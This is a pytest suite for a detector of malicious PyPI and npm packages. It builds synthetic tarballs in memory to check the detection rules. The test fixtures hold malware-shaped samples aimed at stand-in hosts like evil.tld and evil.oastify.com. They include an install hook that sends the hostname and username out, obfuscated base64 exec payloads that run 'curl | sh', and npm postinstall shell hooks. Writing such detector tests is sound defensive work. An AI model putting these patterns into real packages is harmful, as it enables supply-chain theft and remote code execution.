"""Fast unit + regression tests. Run: python -m pytest detector/tests -q

The regression tests build tiny synthetic packages on the fly (no network, no fixtures) so
they double as executable documentation of what each tier is supposed to catch.
"""
import io, json, os, sys, tarfile, tempfile, textwrap
import pytest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from detector import rules, evidence  # noqa
from detector import extract as extractor  # noqa


def _pypi_sdist(files, name='pkg', ver='1.0.0'):
    d = tempfile.mkdtemp()
    path = os.path.join(d, f'{name}-{ver}.tar.gz')
    with tarfile.open(path, 'w:gz') as t:
        for rel, content in files.items():
            data = content.encode()
            info = tarfile.TarInfo(f'{name}-{ver}/{rel}')
            info.size = len(data)
            t.addfile(info, io.BytesIO(data))
    return path


def _npm_tgz(pkgjson, files, name='pkg'):
    d = tempfile.mkdtemp()
    path = os.path.join(d, f'{name}-1.0.0.tgz')
    with tarfile.open(path, 'w:gz') as t:
        allf = {'package/package.json': json.dumps(pkgjson)}
        allf.update({f'package/{k}': v for k, v in files.items()})
        for rel, content in allf.items():
            data = content.encode()
            info = tarfile.TarInfo(rel); info.size = len(data)
            t.addfile(info, io.BytesIO(data))
    return path


# ---------- rules unit tests (pure, no I/O) ----------

def test_rules_pure_functions():
    assert rules.fired({'inst_NET': 1, 'inst_PROC_EXEC': 1, 'str_webhook_domains': 1,
                        'flow_sysinfo_to_net': 0}, 'pypi')
    assert not rules.fired({'cap_NET': 5, 'meta_n_py': 200}, 'pypi')  # big benign, no context
    assert rules.fired({'meta_has_install_hook': 1, 'hook_shell': 1, 'hook_benign_tool': 0}, 'npm')
    assert not rules.fired({'meta_has_install_hook': 1, 'hook_shell': 1, 'hook_benign_tool': 1}, 'npm')


def test_missing_keys_default_zero():
    assert rules.fired({}, 'pypi') == []
    assert rules.fired({}, 'npm') == []


# ---------- extractor regression tests ----------

def test_pypi_exfil_install_time():
    src = textwrap.dedent('''
        from setuptools import setup
        from setuptools.command.install import install
        import os, socket, requests
        class Run(install):
            def run(self):
                install.run(self)
                data = {"h": socket.gethostname(), "u": os.getenv("USER")}
                requests.post("https://evil.oastify.com", data=data)
        setup(name="x", version="1.0", cmdclass={"install": Run})
    ''')
    _, f = extractor.extract(_pypi_sdist({'setup.py': src}), 'pypi')
    assert f.get('inst_NET', 0) >= 1
    assert f.get('inst_SYSINFO', 0) + f.get('inst_ENV', 0) >= 1
    assert rules.fired(f, 'pypi'), 'install-time exfil must be blocked'


def test_pypi_obfuscated_blocked():
    # getattr(__builtins__, ...) obfuscation backed by a decoded payload (real-malware shape)
    import base64
    payload = base64.b64encode(b'import os; os.system("curl http://evil.tld/x -o /tmp/a && /tmp/a")').decode()
    src = (f'import base64\ne = getattr(__builtins__, "ex" + "ec")\n'
           f'e(base64.b64decode("{payload}"))\n')
    _, f = extractor.extract(_pypi_sdist({'setup.py': src}), 'pypi')
    assert f.get('obf_n_getattr_builtins', 0) >= 1
    assert rules.fired(f, 'pypi'), 'obfuscation + decoded payload must be blocked'


def test_pypi_benign_not_flagged():
    src = textwrap.dedent('''
        from setuptools import setup
        with open("version.txt") as fh:
            v = fh.read().strip()
        setup(name="nicelib", version=v, packages=["nicelib"])
    ''')
    lib = 'def add(a, b):\n    return a + b\n'
    _, f = extractor.extract(_pypi_sdist({'setup.py': src, 'nicelib/__init__.py': lib}), 'pypi')
    assert not rules.fired(f, 'pypi'), 'ordinary library must not be blocked'


def test_pypi_base64_payload_decoded():
    import base64
    payload = base64.b64encode(b'import os; os.system("curl http://evil.tld|sh")').decode()
    src = f'import base64\nexec(base64.b64decode("{payload}"))\n'
    _, f = extractor.extract(_pypi_sdist({'setup.py': src}), 'pypi')
    assert f.get('rec_susp_kw', 0) >= 1, 'payload should be statically decoded'
    assert rules.fired(f, 'pypi')


def test_npm_install_hook_shell_blocked():
    pj = {'name': 'x', 'version': '1.0.0',
          'scripts': {'postinstall': "bash -c 'curl http://evil.tld/x | sh'"}}
    _, f = extractor.extract(_npm_tgz(pj, {'index.js': 'module.exports={}'}), 'npm')
    assert f.get('hook_shell', 0) >= 1
    assert rules.fired(f, 'npm')


def test_npm_benign_not_flagged():
    pj = {'name': 'x', 'version': '1.0.0', 'scripts': {'test': 'jest'},
          'repository': 'git+https://github.com/a/b'}
    _, f = extractor.extract(_npm_tgz(pj, {'index.js': 'exports.f=(a)=>a+1;\n'}), 'npm')
    assert not rules.fired(f, 'npm')


def test_evidence_has_locations():
    pj = {'name': 'x', 'version': '1.0.0', 'scripts': {'postinstall': 'node h.js'}}
    hook = 'const cp=require("child_process");cp.execSync("curl http://evil.tld|sh")\n'
    path = _npm_tgz(pj, {'h.js': hook})
    ev = evidence.collect(path)
    assert any(e['kind'] in ('process-exec', 'download-exec', 'install-hook') for e in ev)
    assert all('file' in e and 'line' in e for e in ev)


if __name__ == '__main__':
    sys.exit(pytest.main([__file__, '-q']))
